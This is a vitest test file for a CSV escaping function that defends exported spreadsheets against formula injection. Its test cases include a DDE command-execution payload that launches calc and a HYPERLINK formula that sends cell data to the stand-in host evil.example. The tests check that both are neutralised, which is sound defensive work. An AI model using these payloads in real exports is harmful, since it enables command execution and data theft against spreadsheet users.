import { describe, expect, it } from "vitest";
import { escapeCsvValue } from "./csv-escape";

const FORMULA_CELL_PATTERN = /^\s*[=+\-@\t\r]/;
const BARE_STRUCTURAL_PATTERN = /[",\r\n]/;

const ESCAPE_CASES: { name: string; input: string; expected: string }[] = [
  { name: "leading equals", input: "=1+1", expected: "'=1+1" },
  { name: "leading plus", input: "+1+1", expected: "'+1+1" },
  { name: "leading minus", input: "-1+1", expected: "'-1+1" },
  { name: "leading at", input: "@SUM(A1)", expected: "'@SUM(A1)" },
  { name: "leading tab trigger", input: "\t=1+1", expected: "'\t=1+1" },
  { name: "leading CR trigger", input: "\r=1+1", expected: '"\'\r=1+1"' },
  { name: "lone tab", input: "\t", expected: "'\t" },
  { name: "space before equals", input: " =1+1", expected: "' =1+1" },
  { name: "tabs before plus", input: "\t\t+1+1", expected: "'\t\t+1+1" },
  {
    name: "space and tab before at",
    input: " \t@SUM(A1)",
    expected: "' \t@SUM(A1)",
  },
  { name: "LF before equals", input: "\n=1+1", expected: '"\'\n=1+1"' },
  {
    name: "non-breaking space before equals",
    input: "\u00a0=1+1",
    expected: "'\u00a0=1+1",
  },
  {
    name: "command execution payload",
    input: "=cmd|' /c calc'!A0",
    expected: "'=cmd|' /c calc'!A0",
  },
  {
    name: "data-exfiltration hyperlink",
    input: '=HYPERLINK("http://evil.example/?d="&A1,"click")',
    expected: '"\'=HYPERLINK(""http://evil.example/?d=""&A1,""click"")"',
  },
  {
    name: "embedded comma",
    input: "Lovelace, Ada",
    expected: '"Lovelace, Ada"',
  },
  {
    name: "embedded quote",
    input: 'Ada "AL" Lovelace',
    expected: '"Ada ""AL"" Lovelace"',
  },
  { name: "embedded LF", input: "Ada\nLovelace", expected: '"Ada\nLovelace"' },
  { name: "embedded CR", input: "Ada\rLovelace", expected: '"Ada\rLovelace"' },
  {
    name: "embedded CRLF",
    input: "Ada\r\nLovelace",
    expected: '"Ada\r\nLovelace"',
  },
  { name: "ordinary name", input: "Ada Lovelace", expected: "Ada Lovelace" },
  {
    name: "unattributed sentinel",
    input: "Unattributed",
    expected: "Unattributed",
  },
  { name: "empty", input: "", expected: "" },
  {
    name: "interior at sign",
    input: "ada@example.com",
    expected: "ada@example.com",
  },
];

describe("escapeCsvValue", () => {
  it.each(ESCAPE_CASES)("escapes $name", ({ input, expected }) => {
    expect(escapeCsvValue(input)).toBe(expected);
  });

  it.each(ESCAPE_CASES)(
    "leaves $name inert once the field is parsed back",
    ({ input }) => {
      expect(
        FORMULA_CELL_PATTERN.test(parseCsvField(escapeCsvValue(input)))
      ).toBe(false);
    }
  );

  it.each(ESCAPE_CASES)(
    "keeps $name inside one field and one record",
    ({ input }) => {
      const field = escapeCsvValue(input);
      if (field.startsWith('"')) {
        expect(field.endsWith('"')).toBe(true);
        expect(field.slice(1, -1).replaceAll('""', "")).not.toContain('"');
        return;
      }
      expect(BARE_STRUCTURAL_PATTERN.test(field)).toBe(false);
    }
  );

  it("emits no apostrophe marker for a value that triggered nothing", () => {
    expect(escapeCsvValue("Ada Lovelace")).not.toContain("'");
    expect(escapeCsvValue("")).toBe("");
  });

  it("escapes numeric fields through the same path", () => {
    expect(escapeCsvValue(1234)).toBe("1234");
  });
});

function parseCsvField(field: string): string {
  if (field.startsWith('"') && field.endsWith('"') && field.length >= 2) {
    return field.slice(1, -1).replaceAll('""', '"');
  }
  return field;
}
